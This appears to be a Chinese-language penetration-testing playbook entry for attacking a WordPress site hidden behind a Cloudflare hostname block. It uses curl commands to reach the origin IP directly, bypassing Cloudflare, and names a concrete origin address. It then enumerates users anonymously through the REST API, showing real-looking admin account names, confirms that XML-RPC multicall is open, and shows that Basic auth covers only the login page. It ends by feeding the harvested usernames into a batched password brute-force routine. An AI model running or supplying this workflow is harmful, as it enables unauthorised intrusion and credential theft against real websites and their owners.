# CF 前置主机名的源站其实是兄弟子域的同一个 WordPress

> 适用：某个子域被 Cloudflare **按主机名整站封锁**（不是路径/WAF 规则），且同 zone 兄弟子域解析到非 CDN 段 IP。
> 目标形态：WordPress + nginx，wp-login/wp-admin 挂了 Basic 认证，REST 与 XMLRPC 却没挂。

## 0) 前置与基线

- 公网走正常 DNS/CF 路径，任意路径、任意 HTTP 版本都返回同一块封禁页：
  ```bash
  curl -sk -A "$UA" -D - 'https://<ALIAS>/wp-json/' -o /dev/null
  # HTTP/2 403
  # server: cloudflare
  # cf-ray: xxxxx-GIG
  # title: Attention Required! | Cloudflare
  # body: Sorry, you have been blocked / You are unable to access <domain>
  ```
  全路径同块页 ⇒ CF 侧按**主机名**硬封，绕路径（加斜杠、?rest_route=、%2f 编码）无效。

- 找源站：同 zone 兄弟子域（canonical 那个，如 `blog-jp.<corp>`）的 A 记录若在非 CF 段，
  很可能就是同一台机器（本例 AWS `18.163.72.42`）。
  ```bash
  dig +short A <SIB>
  ```
- 执行机若有系统代理 / fake-ip 代理，**必须** `--noproxy '*'`，否则 `--resolve` 被 CONNECT 代理吞掉，
  只会拿回 CF 的 403，得到假阴性。

## 1) 定性：别名与兄弟子域是同一个 WordPress 实例

```bash
curl -sk --noproxy '*' --resolve <ALIAS>:443:<IP> \
  -A "$UA" -D - 'https://<ALIAS>/' -o /dev/null
```

实测回显：
```
HTTP/1.1 301 Moved Permanently
Location: https://<SIB>/
X-Redirect-By: WordPress
Access-Control-Allow-Origin: https://<beta-host>
```

判据（三条同时成立即可定论）：
- `301`
- `Location:` 指向兄弟子域
- `X-Redirect-By: WordPress`

含义：这个 Host 由 WordPress 自己接管，按 `siteurl` 把别名 301 到 canonical 域 —— 两个主机名指向
**同一 DOCUMENT_ROOT / 同一实例**，不是"另一套部署"。
（与站群同源判定的结论一致：别指望在同 IP 的别名里找"未加固的那一份"。）

## 2) 匿名枚举用户（REST，零凭据）

```bash
curl -sk --noproxy '*' --resolve <ALIAS>:443:<IP> -A "$UA" \
  'https://<ALIAS>/wp-json/wp/v2/users?per_page=100'
```

实测：`200 OK / 1471B`
```json
[{"id":2,"name":"abc media","slug":"abc_media", ...},
 {"id":1,"name":"jpadmin", ...}]
```

- `200 + JSON 数组` ⇒ 匿名用户集合开放
- `slug` 就是 `wp-login.php` / XML-RPC 的登录名
- 若 permalink 未开导致 404，等价入口：`/?rest_route=/wp/v2/users&per_page=100`

## 3) 确认 XML-RPC 与 multicall

```bash
curl -sk --noproxy '*' --resolve <ALIAS>:443:<IP> -A "$UA" \
  -H 'Content-Type: text/xml' \
  --data '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>' \
  'https://<ALIAS>/xmlrpc.php'
```

实测：`200 OK / 4653B`，正文含 `system.listMethods`、`system.multicall`、`wp.getUsersBlogs`。
再用 `system.multicall` 包一个 `demo.sayHello`，返回 `Hello!` 即确认 multicall 真能执行（不是只列方法名）。

阴性对照（必做，校准失败特征）：
`wp.getUsersBlogs(NO_SUCH_USER:x)` → `faultCode 403 Incorrect username or password`。

## 4) 保护面不一致（为什么"401"不代表安全）

```bash
curl -sk --noproxy '*' --resolve <ALIAS>:443:<IP> -D - 'https://<ALIAS>/wp-login.php' -o /dev/null
```

实测回显：
```
HTTP/1.1 401 Unauthorized
Server: nginx
WWW-Authenticate: Basic realm="Restricted Site"
```

但**同一主机、同一 vhost** 下：
- `/wp-json/wp/v2/users` → 200
- `/xmlrpc.php` → 200

⇒ Basic 认证只写在 wp-login/wp-admin 的 location 里，REST / XML-RPC 不在其保护范围。
这是常见的"以为整站上了 Basic"的误判点，必须先单发对照。

## 5) 阴性对照：CF 侧确实只封主机名

```bash
curl -sk -A "$UA" -D - 'https://<ALIAS>/wp-json/' -o /dev/null   # 不加 --resolve
```
→ `HTTP/2 403`，`cf-ray` 存在，正文 `Sorry, you have been blocked / You are unable to access <domain>`。

结论：CF 边缘只遮挡该主机名，源站上的 WordPress 漏洞面一点没缓解。

## 6) 后续动作

- 拿到的 slug 直接喂 `wordpress-xml-rpc-system.multicall-批量口令爆破-含判定特征校准`（kb id 177），
  `BATCH` 取 10~50、串行控速，先单发 `wp.getUsersBlogs` 复核命中。
- 枚举面扩展（`/wp-json/` namespaces、media 清单、版本指纹）见 kb id 14091。
- 若 Basic 认证有弱口令面，参考 realm 名做定向字典；但注意 Basic 与 WP 登录是两套凭据。

## 失败常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 加了 --resolve 仍 403 + cf-ray | 流量仍经代理/CF：加 `--noproxy '*'`；确认 URL 用的是别名而非跳到 CF 的 CNAME |
| 连接超时 / 空回 | 源站 IP 已变或只开 80：重新 dig 兄弟子域；试 `http://<IP>/` 带 `Host: <ALIAS>` |
| 301 指到完全不相关的域 | 该 Host 不在这个 vhost 的 server_name 列表里，换其它兄弟子域当候选 Host |
| /wp-json/wp/v2/users 404 | 固定链接未开 → `/?rest_route=/wp/v2/users`；或被插件禁用 → `/?author=N` 交叉验证 |
| xmlrpc.php 405/403 | 服务端禁用 XML-RPC（插件/主机）；本条路线放弃，退回 wp-login 单发 |
| 200 但空数组 `[]` | 站点把匿名用户集合过滤空，改走 `/?author=1` 的 301 跳转拿 slug |

## 定级

单看是用户名枚举（low）；与开放的 `system.multicall` 组合后省掉"猜用户名 + 每请求 1 组口令"的成本，
并把 CF 封锁与 Basic 认证两层防护同时绕过。实战中通常按 medium 评估其组合价值。